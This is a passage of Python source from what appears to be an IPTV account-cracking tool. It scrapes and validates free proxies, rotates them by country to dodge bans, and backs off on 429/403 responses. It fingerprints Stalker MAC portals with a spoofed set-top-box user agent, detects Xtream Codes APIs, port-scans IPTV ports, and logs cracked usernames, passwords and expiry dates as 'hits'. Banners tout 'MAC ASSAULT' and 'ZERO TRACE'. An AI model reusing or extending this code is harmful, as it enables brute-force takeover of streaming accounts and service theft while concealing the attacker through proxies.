                    'User-Agent': _ua(), 'Accept': 'text/plain,*/*'})
            if r.status_code != 200:
                continue
            for line in r.text.splitlines():
                if total >= cap:
                    break
                p = _normalize_proxy_line(line, forced_scheme=hint)
                if not p or p in seen:
                    continue
                seen.add(p)
                total += 1
                sc = _proxy_scheme_of(p)
                if sc in by_scheme:
                    by_scheme[sc].add(p)
                else:
                    by_scheme['http'].add(p)
        except Exception:
            continue
    return by_scheme, total


_PROXY_VALIDATE_ENDPOINTS = (
    ("http://httpbin.org/ip", "origin"),
    ("https://api.ipify.org?format=json", "ip"),
    ("http://icanhazip.com", None),
    ("https://ifconfig.me/ip", None))


def _validate_one(url, timeout=PROXY_VALIDATE_TIMEOUT):
    proxies = {'http': url, 'https': url}
    for endpoint, marker in _PROXY_VALIDATE_ENDPOINTS:
        try:
            r = _requests.get(endpoint, proxies=proxies, timeout=timeout, verify=False,
                              headers={'User-Agent': _ua(), 'Accept': '*/*'})
            if r.status_code == 200:
                return True
        except Exception:
            continue
    return False


_EARLY_STOP = _threading.Event()


def _validate_proxies(proxy_list, max_workers=PROXY_VALIDATE_WORKERS,
                      timeout=PROXY_VALIDATE_TIMEOUT, progress_cb=None, time_budget=45.0):
    if not proxy_list:
        return []
    working = []
    lock = _threading.Lock()
    t0 = _time.time()
    done = [0]
    stop = _threading.Event()
    idx = [0]

    def _worker():
        while True:
            if stop.is_set() or STOP_FLAG.is_set() or _EARLY_STOP.is_set():
                return
            if (_time.time() - t0) > time_budget:
                return
            with lock:
                i = idx[0]
                idx[0] += 1
            if i >= len(proxy_list):
                return
            p = proxy_list[i]
            try:
                ok = _validate_one(p, timeout)
            except Exception:
                ok = False
            with lock:
                if ok:
                    working.append(p)
                done[0] += 1
                d = done[0]
                w = len(working)
            if progress_cb and (d % 25 == 0 or ok):
                try:
                    progress_cb(d, len(proxy_list), w)
                except Exception:
                    pass
    workers = min(max_workers, max(1, len(proxy_list)))
    workers = min(workers, 256)
    ths = []
    for _ in range(workers):
        try:
            t = _threading.Thread(target=_worker, daemon=True)
            t.start()
            ths.append(t)
        except Exception:
            pass
    try:
        while True:
            if _EARLY_STOP.is_set() or STOP_FLAG.is_set():
                break
            if (_time.time() - t0) > time_budget:
                break
            if not any(t.is_alive() for t in ths):
                break
            _time.sleep(0.10)
    except Exception:
        pass
    stop.set()
    return working


# ═══════════════════════════════════════════════════════════════════
#  VIRTUAL VPN (country tunnel) + BEST-SERVER
# ═══════════════════════════════════════════════════════════════════
VPN_COUNTRIES = [
    ('US', 'United States', '🇺🇸'), ('GB', 'United Kingdom', '🇬🇧'),
    ('CA', 'Canada', '🇨🇦'), ('IE', 'Ireland', '🇮🇪'),
    ('AU', 'Australia', '🇦🇺'), ('NZ', 'New Zealand', '🇳🇿'),
    ('DE', 'Germany', '🇩🇪'), ('FR', 'France', '🇫🇷'),
    ('NL', 'Netherlands', '🇳🇱'), ('ES', 'Spain', '🇪🇸'),
    ('IT', 'Italy', '🇮🇹'), ('SE', 'Sweden', '🇸🇪'),
    ('NO', 'Norway', '🇳🇴'), ('FI', 'Finland', '🇫🇮'),
    ('DK', 'Denmark', '🇩🇰'), ('CH', 'Switzerland', '🇨🇭'),
    ('AT', 'Austria', '🇦🇹'), ('BE', 'Belgium', '🇧🇪'),
    ('PT', 'Portugal', '🇵🇹'), ('PL', 'Poland', '🇵🇱'),
    ('RU', 'Russia', '🇷🇺'), ('UA', 'Ukraine', '🇺🇦'),
    ('TR', 'Turkey', '🇹🇷'), ('BR', 'Brazil', '🇧🇷'),
    ('MX', 'Mexico', '🇲🇽'), ('AR', 'Argentina', '🇦🇷'),
    ('IN', 'India', '🇮🇳'), ('JP', 'Japan', '🇯🇵'),
    ('KR', 'South Korea', '🇰🇷'), ('SG', 'Singapore', '🇸🇬'),
    ('HK', 'Hong Kong', '🇭🇰'), ('ZA', 'South Africa', '🇿🇦'),
    ('AE', 'UAE', '🇦🇪'), ('SA', 'Saudi Arabia', '🇸🇦'),
    ('IL', 'Israel', '🇮🇱'), ('GR', 'Greece', '🇬🇷'),
    ('RO', 'Romania', '🇷🇴'), ('CZ', 'Czechia', '🇨🇿'),
]
VPN_CC_TO_NAME = {cc: (name, flag) for cc, name, flag in VPN_COUNTRIES}

_VPN_STATE = {
    'enabled': False, 'country': 'US', 'mode': 'manual',
    'picked_proxy': None, 'country_proxies': {}, 'cached_at': 0.0,
}
_VPN_LOCK = _threading.RLock()


def vpn_is_active():
    with _VPN_LOCK:
        return bool(_VPN_STATE.get('enabled')
                    and _VPN_STATE.get('picked_proxy'))


def _vpn_check_proxy_country(proxy_url, timeout=5):
    try:
        r = _requests.get('http://ip-api.com/json/?fields=countryCode,query',
                          proxies={'http': proxy_url, 'https': proxy_url},
                          timeout=timeout, verify=False)
        if r.status_code == 200:
            d = r.json()
            return (proxy_url, (d.get('countryCode') or '').upper())
    except Exception:
        pass
    return (proxy_url, None)


def vpn_build_country_pool(max_check=80, progress_cb=None):
    try:
        with _PROXY_LOCK:
            pool = list(_PROXY_LIST)
        if not pool:
            return {}
        import concurrent.futures as _cf
        result = {}

        def _work():
            with _cf.ThreadPoolExecutor(max_workers=32) as ex:
                futs = [ex.submit(_vpn_check_proxy_country, p)
                        for p in pool[:max_check]]
                for fut in _cf.as_completed(futs, timeout=40):
                    try:
                        p, cc = fut.result(timeout=0.5)
                        if cc:
                            result.setdefault(cc, []).append(p)
                    except Exception:
                        continue
            if not result:
                result['??'] = list(pool[:40])
            with _VPN_LOCK:
                _VPN_STATE['country_proxies'] = result
                _VPN_STATE['cached_at'] = _time.time()
        if progress_cb:
            try:
                progress_cb(
                    f"VPN map: {sum(len(v) for v in result.values())} proxies tagged")
            except Exception:
                pass
        _work()
        return result
    except Exception:
        return {}


def vpn_best_proxy():
    with _VPN_LOCK:
        mapping = dict(_VPN_STATE.get('country_proxies') or {})
    candidates = []
    for cc, lst in mapping.items():
        for p in lst[:4]:
            candidates.append((cc, p))
    if not candidates:
        with _PROXY_LOCK:
            candidates = [('??', p) for p in list(_PROXY_LIST)[:40]]
    best = None
    best_ms = 9_999_999
    best_cc = '??'
    for cc, p in candidates[:48]:
        try:
            t0 = _time.time()
            r = _requests.get('http://ip-api.com/json/?fields=countryCode',
                              proxies={'http': p, 'https': p},
                              timeout=5, verify=False)
            if r.status_code == 200:
                ms = int((_time.time() - t0) * 1000)
                if ms < best_ms:
                    best_ms, best, best_cc = ms, p, cc
        except Exception:
            continue
    return (best_cc, best, best_ms) if best else (None, None, None)


def vpn_enable(country_code=None, mode='manual', status_cb=None):
    def _w():
        with _VPN_LOCK:
            _VPN_STATE['enabled'] = True
            if country_code:
                _VPN_STATE['country'] = country_code
            _VPN_STATE['mode'] = mode
        if status_cb:
            status_cb("VPN: mapping proxies by country...")
        stale = (_time.time() - _VPN_STATE.get('cached_at', 0)) > 300
        if stale or not _VPN_STATE.get('country_proxies'):
            vpn_build_country_pool(progress_cb=status_cb)
        if mode == 'auto':
            if status_cb:
                status_cb("VPN: benchmarking best exit node...")
            cc, p, ms = vpn_best_proxy()
            with _VPN_LOCK:
                _VPN_STATE['picked_proxy'] = p
                if cc:
                    _VPN_STATE['country'] = cc
            if p and status_cb:
                flag = VPN_CC_TO_NAME.get(cc, ('?', '?'))[1]
                status_cb(f"VPN ✅ best node: {flag} {cc} · {ms} ms")
            elif status_cb:
                status_cb("VPN ❌ no working exit node found")
        else:
            with _VPN_LOCK:
                cc = _VPN_STATE['country']
                lst = list(
                    (_VPN_STATE.get('country_proxies') or {}).get(
                        cc, []))
            if not lst:
                with _PROXY_LOCK:
                    lst = list(_PROXY_LIST)[:50]
            if lst:
                with _VPN_LOCK:
                    _VPN_STATE['picked_proxy'] = _random.choice(lst)
                if status_cb:
                    flag = VPN_CC_TO_NAME.get(cc, ('?', '?'))[1]
                    status_cb(
                        f"VPN ✅ {flag} {cc} · node locked ({ len(lst)} avail)")
            else:
                with _VPN_LOCK:
                    _VPN_STATE['picked_proxy'] = None
                if status_cb:
                    status_cb(f"VPN ⚠ no proxies — load proxies first")
    _threading.Thread(target=_w, daemon=True, name='vpn-enable').start()


def vpn_disable():
    with _VPN_LOCK:
        _VPN_STATE['enabled'] = False
        _VPN_STATE['picked_proxy'] = None


def vpn_get_next_proxy():
    try:
        if not vpn_is_active():
            return None
        with _VPN_LOCK:
            cc = _VPN_STATE.get('country', 'US')
            mode = _VPN_STATE.get('mode', 'manual')
            mapping = dict(_VPN_STATE.get('country_proxies') or {})
            picked = _VPN_STATE.get('picked_proxy')
        if mode == 'auto':
            if picked:
                return {'http': picked, 'https': picked}
        lst = mapping.get(cc, []) or []
        if lst:
            p = _random.choice(lst)
            return {'http': p, 'https': p}
        if picked:
            return {'http': picked, 'https': picked}
        with _PROXY_LOCK:
            pool = list(_PROXY_LIST)
        if pool:
            p = _random.choice(pool)
            return {'http': p, 'https': p}
    except Exception:
        pass
    return None


def _get_next_proxy():
    _vpn = vpn_get_next_proxy()
    if _vpn is not None:
        return _vpn
    # Country-locked pool: try same-country proxy as target
    try:
        _target_cc = (STATE.get('server_cc') or '').upper()
        if _target_cc:
            with _PROXY_COUNTRY_LOCK:
                _matched = [p for p, cc in _PROXY_COUNTRY_MAP.items()
                            if cc == _target_cc and p in _PROXY_LIST]
            if _matched:
                _p = _random.choice(_matched)
                return {'http': _p, 'https': _p}
    except Exception:
        pass
    if not _PROXY_LIST:
        return None
    if not STATE.get('proxy_on', False):
        return None
    ptype = STATE.get('proxy_type', 'mixed')
    if ptype == 'none':
        return None
    try:
        with _PROXY_LOCK:
            pool = list(_PROXY_LIST)
    except Exception:
        pool = []
    if not pool:
        return None
    if ptype != 'mixed':
        filtered = [p for p in pool if _proxy_scheme_of(p) == ptype]
        if filtered:
            pool = filtered
        else:
            return None
    if not pool:
        return None
    rotate = STATE.get('proxy_rotate', 'random')
    with _PROXY_ROT_LOCK:
        try:
            if rotate == 'roundrobin':
                i = _PROXY_ROT_IDX[0] % len(pool)
                _PROXY_ROT_IDX[0] = i + 1
                p = pool[i]
            else:
                p = _random.choice(pool)
        except Exception:
            return None
    return {'http': p, 'https': p}


_CPM_WINDOW = _collections.deque(maxlen=100000)
_CPM_LOCK = _threading.Lock()
_CPM_WIN = 15.0
_CPM_SMOOTH = [0.0]
_CPM_CACHE = [0.0, 0.0]
_CPM_CACHE_TTL = 0.15
_CPM_LAST_MARK = [0.0]

# ═══ PER-PORTAL ADAPTIVE BACKOFF — backs off when 429/403 detected ═══
_BAN_STATE = {}  # {portal: {'consecutive_429': int, 'backoff_until': ts, 'total_bans': int}}
_BAN_LOCK = _threading.Lock()


def _ban_record(portal, code):
    """Called when a request to `portal` returns 429/403. Escalates backoff."""
    try:
        now = _time.time()
        with _BAN_LOCK:
            st = _BAN_STATE.setdefault(portal, {
                'consecutive_429': 0, 'backoff_until': 0.0, 'total_bans': 0})
            if code in (429, 403, 503):
                st['consecutive_429'] += 1
                st['total_bans'] += 1
                # 1s, 2s, 4s, 8s, 15s, 30s max
                backoff = min(30.0, 1.0 * (2 ** (st['consecutive_429'] - 1)))
                st['backoff_until'] = now + backoff
            else:
                st['consecutive_429'] = max(0, st['consecutive_429'] - 1)
    except Exception:
        pass


def _ban_should_pause(portal):
    """Returns (should_pause: bool, pause_for: float)."""
    try:
        now = _time.time()
        with _BAN_LOCK:
            st = _BAN_STATE.get(portal)
            if not st:
                return (False, 0.0)
            wait = st['backoff_until'] - now
            if wait > 0:
                return (True, wait)
            return (False, 0.0)
    except Exception:
        return (False, 0.0)


def _ban_wait(portal):
    """Call this in workers before hitting portal — respects backoff."""
    try:
        should, wait = _ban_should_pause(portal)
        if should and wait > 0:
            # sleep in small chunks so STOP_FLAG can interrupt
            end = _time.time() + min(wait, 30.0)
            while _time.time() < end:
                if STOP_FLAG.is_set() or EXIT_FLAG.is_set():
                    return
                _time.sleep(min(0.5, max(0.0, end - _time.time())))
    except Exception:
        pass


def _cpm_mark():
    try:
        now = _time.time()
        with _CPM_LOCK:
            _CPM_WINDOW.append(now)
            _CPM_LAST_MARK[0] = now
            cutoff = now - _CPM_WIN
            while _CPM_WINDOW and _CPM_WINDOW[0] < cutoff:
                _CPM_WINDOW.popleft()
    except Exception:
        pass


def _cpm_value(force=False):
    try:
        now = _time.time()
        if not force and (now - _CPM_CACHE[1]) < _CPM_CACHE_TTL:
            return int(_CPM_CACHE[0])
        with _CPM_LOCK:
            cutoff = now - _CPM_WIN
            while _CPM_WINDOW and _CPM_WINDOW[0] < cutoff:
                _CPM_WINDOW.popleft()
            c = len(_CPM_WINDOW)
            span = (now - _CPM_WINDOW[0]) if c > 0 else 0.0
            last_mark = _CPM_LAST_MARK[0]

        idle_secs = (now - last_mark) if last_mark > 0 else 999999.0

        if c >= 2 and span >= 1.0:
            # Active scanning: compute real rate from window
            raw = c * (60.0 / span)
            _CPM_SMOOTH[0] = 0.70 * raw + 0.30 * _CPM_SMOOTH[0]
        elif c >= 1:
            # Very few samples: keep last value, only seed if near-zero
            if _CPM_SMOOTH[0] < 1.0:
                _CPM_SMOOTH[0] = c * (60.0 / max(1.0, span))
        else:
            # Empty window: decay gracefully
            if idle_secs > 25.0:
                # Truly idle — flush to zero
                _CPM_SMOOTH[0] = 0.0
            elif idle_secs > 10.0:
                # Slow decay after long pause
                _CPM_SMOOTH[0] = _CPM_SMOOTH[0] * 0.92
            else:
                # Brief pause — barely decay, keep showing real rate
                _CPM_SMOOTH[0] = _CPM_SMOOTH[0] * 0.97

        _CPM_CACHE[0] = _CPM_SMOOTH[0]
        _CPM_CACHE[1] = now
        return int(_CPM_SMOOTH[0])
    except Exception:
        return 0


_HIT_LOG = _collections.deque(maxlen=50)
_HIT_LOG_LOCK = _threading.Lock()


def _hit_log_add(user, pwd, expiry, mode='M3U'):
    try:
        with _HIT_LOG_LOCK:
            _HIT_LOG.append((_time.time(), user, pwd, expiry, mode))
    except Exception:
        pass


def _hit_log_get():
    try:
        with _HIT_LOG_LOCK:
            return list(_HIT_LOG)
    except Exception:
        return []


_MAC_RECENT = _collections.deque(maxlen=12)
_MAC_RECENT_LOCK = _threading.Lock()


def _mac_recent_add(mac, status, expiry='-'):
    try:
        with _MAC_RECENT_LOCK:
            _MAC_RECENT.append((_time.time(), str(mac)[:17], str(status)[:10], expiry))
    except Exception:
        pass


def _mac_recent_get():
    try:
        with _MAC_RECENT_LOCK:
            return list(_MAC_RECENT)
    except Exception:
        return []


MILITARY_BANNER_LINES = [
    "═══  📡 PHANTOM RADAR  ═══  Bay: Entertainmet  ═══  ZERO TRACE · MAXIMUM IMPACT  ═══",
    "═══  ✦ 𝐌𝐎𝐈𝐒𝐄𝐒 𝐈𝐒𝐀𝐈𝐀𝐇 ✦  ═══  NIGHTFALL COMMAND  ═══  TACTICAL OPERATIONS ACTIVE  ═══",
    "═══  🪖 M3U STRIKE · MAC ASSAULT · PROXY GHOST · DNS FUSION  🪖  ═══",
    "═══  ⚔ HUNT IN SILENCE  ═══  STRIKE IN DARKNESS  ═══  VANISH IN SHADOW  ⚔  ═══",
    "═══  🌙 THE NIGHT HAS FANGS  ═══  SILENT STRIKE · ZERO TRACE  ═══  🌙",
]
_STAR_FRAMES = ['✦', '✧', '✶', '✷', '✸']

_RADAR_LOCK = _threading.Lock()
_RADAR_BLIPS = []
_RADAR_TOTAL = 0
_RADAR_LAST_PING = [0.0]
_RADAR_HIT_FLASH = [0.0]


def radar_add_blip(is_hit=True):
    global _RADAR_TOTAL
    try:
        now = _time.time()
        with _RADAR_LOCK:
            ang = _random.uniform(0, 360)
            dist = _random.uniform(0.20, 0.92)
            _RADAR_BLIPS.append([ang, dist, now, now + 14.0, is_hit])
            if len(_RADAR_BLIPS) > 32:
                del _RADAR_BLIPS[:-32]
            _RADAR_TOTAL += 1
            if is_hit:
                _RADAR_HIT_FLASH[0] = now + 2.0
    except Exception:
        pass


def radar_get_blips():
    try:
        now = _time.time()
        with _RADAR_LOCK:
            _RADAR_BLIPS[:] = [b for b in _RADAR_BLIPS if b[3] > now]
            return list(_RADAR_BLIPS), _RADAR_HIT_FLASH[0]
    except Exception:
        return [], 0.0

# ═══════════════════════════════════════════════════════════════════
#  DNS / PORT / HUNT — TCP-FIRST
# ═══════════════════════════════════════════════════════════════════


def _raw_tcp_probe(host, port, timeout=3):
    try:
        s = socket.create_connection((host, int(port)), timeout=timeout)
        try:
            s.close()
        except Exception:
            pass
        return True
    except Exception:
        return False


def _http_probe(host, scheme, path, timeout=5):
    try:
        url = f"{scheme}://{host}{path}"
        r = _requests.get(url, timeout=timeout, verify=False, stream=True, allow_redirects=False,
                          headers={'User-Agent': _ua(), 'Accept': '*/*',
                                   'Accept-Encoding': 'gzip, deflate', 'Connection': 'close'})
        code = r.status_code
        srv = r.headers.get('Server', '') or ''
        cf = ('cf-ray' in {k.lower() for k in r.headers.keys()}
              ) or ('cloudflare' in srv.lower())
        try:
            r.close()
        except Exception:
            pass
        return (True, code, srv or '-', cf)
    except Exception:
        return (False, None, None, False)


def _geo(ip, timeout=5):
    try:
        r = _requests.get(
            f"http://ip-api.com/json/{ip}?fields=status,country,countryCode,regionName,region,city,zip,lat,lon,timezone,isp,org,as,asname,reverse,mobile,proxy,hosting,query",
            timeout=timeout)
        d = r.json()
        if d.get('status') == 'success':
            return d
    except Exception:
        pass
    return {}


_GEO_CACHE = {}


def _geo_cached(ip, timeout=4):
    try:
        if ip in _GEO_CACHE:
            return _GEO_CACHE[ip]
        g = _geo(ip, timeout) or {}
        _GEO_CACHE[ip] = g
        if len(_GEO_CACHE) > 5000:
            try:
                _GEO_CACHE.clear()
            except Exception:
                pass
        return g
    except Exception:
        return {}


def _tls_cert_info(host, timeout=4):
    try:
        import ssl as _ssl
        ctx = _ssl.create_default_context()
        ctx.check_hostname = False
        ctx.verify_mode = _ssl.CERT_NONE
        with socket.create_connection((host, 443), timeout=timeout) as sock:
            with ctx.wrap_socket(sock, server_hostname=host) as ssock:
                cert = ssock.getpeercert()
                if not cert:
                    return {}
                issuer = dict(x[0] for x in cert.get('issuer', []))
                subject = dict(x[0] for x in cert.get('subject', []))
                return {'issuer_o': issuer.get('organizationName', '-'),
                        'issuer_cn': issuer.get('commonName', '-'),
                        'subject_cn': subject.get('commonName', '-'),
                        'not_before': cert.get('notBefore', '-'),
                        'not_after': cert.get('notAfter', '-')}
    except Exception:
        return {}


def _reverse_dns(ip):
    try:
        return socket.gethostbyaddr(ip)[0]
    except Exception:
        return '-'


def _resolve_via_public_dns(host):
    try:
        r = _requests.get(f"https://1.1.1.1/dns-query?name={host}&type=A",
                          headers={'Accept': 'application/dns-json'}, timeout=5, verify=False)
        d = r.json()
        for ans in d.get('Answer', []):
            if ans.get('type') == 1:
                return ans.get('data')
    except Exception:
        pass
    try:
        r = _requests.get(
            f"https://dns.google/resolve?name={host}&type=A",
            timeout=5,
            verify=False)
        d = r.json()
        for ans in d.get('Answer', []):
            if ans.get('type') == 1:
                return ans.get('data')
    except Exception:
        pass
    return None


def _fallback_probe_dns(host, ip):
    online = False
    best = '-'
    srv = '-'
    cf = False
    http_port = False
    https_port = False
    tls = {}
    ping_ms = '-'
    if _raw_tcp_probe(host, 443, 4):
        https_port = True
        online = True
        best = 'TCP/443'
    if _raw_tcp_probe(host, 80, 4):
        http_port = True
        if not online:
            online = True
            best = 'TCP/80'
    try:
        target_port = 443 if https_port else (80 if http_port else 443)
        t0 = _time.time()
        s = socket.create_connection((host, target_port), timeout=3)
        s.close()
        ping_ms = int((_time.time() - t0) * 1000)
    except Exception:
        pass
    for scheme, path in (('https', '/'), ('http', '/'), ('https', '/player_api.php'),
                         ('http', '/player_api.php'), ('https',
                                                       '/get.php'), ('http', '/get.php'),
                         ('http', '/c/'), ('http', '/live/'), ('http', '/panel_api.php')):
        try:
            ok, code, sv, is_cf = _http_probe(host, scheme, path, 5)
            if ok:
                if not online:
                    online = True
                    best = str(code)
                elif best in ('-', 'TCP/80', 'TCP/443'):
                    best = str(code)
                if sv and sv != '-':
                    srv = sv
                if is_cf:
                    cf = True
        except Exception:
            continue
    try:
        tls = _tls_cert_info(host, 4)
    except Exception:
        tls = {}
    gd = {}
    try:
        gd = _geo(ip, 5)
    except Exception:
        gd = {}
    rd = '-'
    try:
        rd = _reverse_dns(ip)
    except Exception:
        rd = '-'
    return {'online': online, 'best': best, 'srv': srv, 'cf': cf, 'http_port': http_port,
            'https_port': https_port, 'tls': tls, 'gd': gd, 'rd': rd, 'ping_ms': ping_ms}


def dns_info(host):
    info = {'hostname': host, 'ip': '-', 'online': False, 'cloudflare': False,
            'country': '-', 'country_code': '', 'city': '-', 'region': '-', 'zip': '-',
            'timezone': '-', 'isp': '-', 'org': '-', 'asn': '-', 'asname': '-', 'reverse': '-',
            'lat': '-', 'lon': '-', 'mobile': False, 'proxy': False, 'hosting': False,
            'status_code': '-', 'server_hdr': '-', 'status': 'UNKNOWN', 'tls': {},
            'ping_ms': '-', 'http_port': False, 'https_port': False}
    try:
        host = host.replace(
            'http://',
            '').replace(
            'https://',
            '').split('/')[0].split(':')[0]
    except Exception:
        return info
    if not host:
        return info

    ip = None
    try:
        ip = socket.gethostbyname(host)
    except Exception:
        ip = None
    if not ip:
        try:
            ip = _resolve_via_public_dns(host)
        except Exception:
            ip = None
    if not ip:
        info['status'] = 'OFFLINE'
        return info
    info['ip'] = ip

    https_open = _raw_tcp_probe(host, 443, 4)
    http_open = _raw_tcp_probe(host, 80, 4)
    info['https_port'] = https_open
    info['http_port'] = http_open

    try:
        target_port = 443 if https_open else (80 if http_open else 443)
        t0 = _time.time()
        s = socket.create_connection((host, target_port), timeout=3)
        s.close()
        info['ping_ms'] = int((_time.time() - t0) * 1000)
    except Exception:
        pass

    online = https_open or http_open
    best = 'TCP/443' if https_open else ('TCP/80' if http_open else '-')
    srv = '-'
    cf = False
    gd = {}
    rd = '-'
    tls = {}

    probes = [('https', '/'), ('http', '/'), ('https', '/player_api.php'), ('http', '/player_api.php'),
              ('https', '/get.php'), ('http', '/get.php'), ('http', '/c/'), ('http', '/live/'), ('http', '/panel_api.php')]
    if _HAS_FUTURES and _TPE is not None:
        try:
            with _TPE(max_workers=8) as pool:
                futs = [pool.submit(_http_probe, host, s, p, 5)
                        for s, p in probes]
                gf = pool.submit(_geo, ip, 5)
                rf = pool.submit(_reverse_dns, ip)
                tf = pool.submit(_tls_cert_info, host, 4)
                try:
                    for f in _as_completed(futs, timeout=15):
                        try:
                            ok, code, sv, is_cf = f.result(timeout=0.1)
                        except Exception:
                            continue
                        if ok:
                            if not online:
                                online = True
                                best = str(code)
                            elif best in ('-', 'TCP/80', 'TCP/443'):
                                best = str(code)
                            if sv and sv != '-':
                                srv = sv
                            if is_cf:
                                cf = True
                except Exception:
                    pass
                try:
                    gd = gf.result(timeout=2)
                except Exception:
                    gd = {}
                try:
                    rd = rf.result(timeout=2)
                except Exception:
                    rd = '-'
                try:
                    tls = tf.result(timeout=2)
                except Exception:
                    tls = {}
        except Exception:
            pass

    if not online:
        try:
            fb = _fallback_probe_dns(host, ip)
            if fb.get('online'):
                online = fb['online']
                best = fb['best']
                if fb.get('srv') and fb['srv'] != '-':
                    srv = fb['srv']
                if fb.get('cf'): cf = True
                if fb.get('http_port'):
                    info['http_port'] = True
                if fb.get('https_port'):
                    info['https_port'] = True
                if fb.get('tls'):
                    tls = fb['tls']
                if fb.get('gd') and not gd:
                    gd = fb['gd']
                if fb.get('rd') and fb['rd'] != '-':
                    rd = fb['rd']
                if fb.get('ping_ms') not in (None, '-', ''):
                    try:
                        info['ping_ms'] = fb['ping_ms']
                    except Exception:
                        pass
        except Exception:
            pass

    if info['http_port'] or info['https_port']:
        online = True
        if best in ('-', None, ''):
            best = 'TCP/443' if info['https_port'] else 'TCP/80'

    info['online'] = online
    if online:
        info['status'] = 'ONLINE'
    else:
        info['status'] = 'UNREACHABLE' if ip else 'OFFLINE'
    info['status_code'] = best
    info['server_hdr'] = srv
    info['cloudflare'] = cf
    info['reverse'] = rd or '-'
    info['tls'] = tls or {}
    if gd:
        info['country'] = gd.get('country', '-')
        info['country_code'] = gd.get('countryCode', '')
        info['region'] = gd.get('regionName', '-')
        info['city'] = gd.get('city', '-')
        info['zip'] = gd.get('zip', '-')
        info['timezone'] = gd.get('timezone', '-')
        info['isp'] = gd.get('isp', '-')
        info['org'] = gd.get('org', '-')
        info['asn'] = gd.get('as', '-')
        info['asname'] = gd.get('asname', '-')
        info['lat'] = gd.get('lat', '-')
        info['lon'] = gd.get('lon', '-')
        info['mobile'] = bool(gd.get('mobile'))
        info['proxy'] = bool(gd.get('proxy'))
        info['hosting'] = bool(gd.get('hosting'))
    return info

# ── detect MAC vs XTREAM ──


def detect_target_type(host, port=None, timeout=6):
    res = {'host': host, 'port': port, 'type': 'UNKNOWN',
           'mac': False, 'xtream': False, 'mac_path': None,
           'mac_detail': '', 'xtream_detail': '',
           'status': '—', 'scheme': 'http'}
    host = (
        host or '').replace(
        'http://',
        '').replace(
            'https://',
        '').split('/')[0]
    hostport = host if not port else f'{host}:{port}'

    mag_ua = ('Mozilla/5.0 (QtEmbedded; U; Linux; C) AppleWebKit/533.3 '
              '(KHTML, like Gecko) MAG200 stbapp ver: 2 rev: 250 Safari/533.3')
    paths = ['portal.php', 'server/load.php', 'stalker_portal/server/load.php',
             'c/portal.php', 'magportal/portal.php']

    for sch in ('http', 'https'):
        for path in paths:
            try:
                url = (f"{sch}://{hostport}/{path}"
                       f"?type=stb&action=handshake&prehash=false&JsHttpRequest=1-xml")
                r = _requests.get(url, timeout=timeout, verify=False,
                                  allow_redirects=False,
                                  headers={'User-Agent': mag_ua, 'Accept': '*/*'})
                txt = (r.text or '')[:400].lower()
                if r.status_code == 200 and ('token' in txt or '"js"' in txt):
                    res['mac'] = True
                    res['mac_path'] = f"{sch}://{hostport}/{path}"
                    res['mac_detail'] = f"Stalker handshake on /{path} ({ sch.upper()})"
                    res['scheme'] = sch
                    break
            except Exception:
                continue
        if res['mac']:
            break

    for sch in ('http', 'https'):
        try:
            url = f"{sch}://{hostport}/player_api.php"
            r = _requests.get(url, timeout=timeout, verify=False,
                              allow_redirects=True,
                              headers={'User-Agent': _ua(), 'Accept': 'application/json,*/*'})
            txt = (r.text or '')[:800].lower()
            if r.status_code == 200 and (
                    'user_info' in txt or 'server_info' in txt):
                res['xtream'] = True
                res['xtream_detail'] = f"Xtream Codes API responding ({ sch.upper()})"
                break
            if r.status_code in (401, 403):
                res['xtream'] = True
                res['xtream_detail'] = f"Xtream API protected (HTTP { r.status_code})"
                break
        except Exception:
            continue

    if res['mac'] and res['xtream']:
        res['type'] = 'BOTH (MAC + Xtream)'
    elif res['mac']:
        res['type'] = 'MAC / STALKER PORTAL'
    elif res['xtream']:
        res['type'] = 'XTREAM CODES API'
    else:
        res['type'] = 'UNKNOWN (not MAC or Xtream)'
    return res


def _dns_with_port(host, port):
    info = dns_info(host)
    try:
        if port:
            p = int(port)
            if _raw_tcp_probe(host.split(':')[0], p, 4):
                info['online'] = True
                info['status'] = 'ONLINE'
                info['status_code'] = f"TCP/{p} OPEN"
                if p in (443, 8443, 4443, 9443):
                    info['https_port'] = True
                else:
                    info['http_port'] = True
    except Exception:
        pass
    return info


COMMON_IPTV_PORTS = [80, 81, 82, 83, 84, 85, 88, 808, 800, 443, 8000, 8001, 8008, 8080, 8081, 8082, 8088,
                     8090, 8091, 8880, 8888, 8889, 9000, 9001, 9080, 9090, 9999, 2052, 2053, 2082, 2083, 2086, 2087, 2095, 2096,
                     3000, 4000, 5000, 5601, 7000, 7001, 7070, 8443, 4443, 9443, 3128, 25461, 25462, 25463]


def _port_scan_one(host, port, timeout=1.5):
    try:
        s = socket.create_connection((host, int(port)), timeout=timeout)
        try:
            s.close()
        except Exception:
            pass
        return True
    except Exception:
        return False


def _port_scan(host, ports=None, timeout=1.5,
               max_workers=64, progress_cb=None):
    try:
        host = str(host).replace(
            'http://',
            '').replace(
            'https://',
            '').split('/')[0].split(':')[0]
    except Exception:
        return []
    if not host:
        return []
    if ports is None:
        ports = COMMON_IPTV_PORTS
    ports = [int(p) for p in ports if 0 < int(p) < 65536]
    open_ports = []
    done = 0
    total = len(ports)
    try:
        if _HAS_FUTURES and _TPE is not None:
            with _TPE(max_workers=min(max_workers, max(1, total))) as pool:
                futs = {
                    pool.submit(
                        _port_scan_one,
                        host,
                        p,
                        timeout): p for p in ports}
                try:
                    for fut in _as_completed(
                            futs, timeout=max(8, timeout * 3)):
                        try:
                            ok = fut.result(timeout=0.1)
                        except Exception:
                            ok = False
                        done += 1
                        if ok:
                            open_ports.append(futs[fut])
                        if progress_cb:
                            try:
                                progress_cb(done, total, len(open_ports))
                            except Exception:
                                pass
                except Exception:
                    pass
        else:
            for i, p in enumerate(ports):
                if _port_scan_one(host, p, timeout):
                    open_ports.append(p)
                if progress_cb:
                    try:
                        progress_cb(i + 1, total, len(open_ports))
                    except Exception:
                        pass
    except Exception:
        pass
    return sorted(set(open_ports))


def _user_status_label(ui):
    if not isinstance(ui, dict):
        return 'UNKNOWN'
    status = ui.get('status')
    edate = ui.get('exp_date')
    exp = None
    try:
        if edate not in (None, '', '0', 0, 'none', 'null', 'false', 'False'):
            n = int(float(edate))
            if n > 0:
                exp = n
    except Exception:
        pass
    now = _time.time()
    if exp:
        if exp < now:
            return 'EXPIRED (offline)'
        days = int((exp - now) // 86400)
        if status and str(status).lower() in ('active', '1', 'enabled'):
            return f'ACTIVE ONLINE ({days}d left)'
        if status and str(status).lower() in (
                'expired', 'banned', 'disabled', 'suspended', 'inactive'):
            return f'DISABLED/{status.upper()}'
        return f'ACTIVE ONLINE ({days}d left)'
    if status is None or str(status).lower() in ('active', '1', 'enabled', ''):
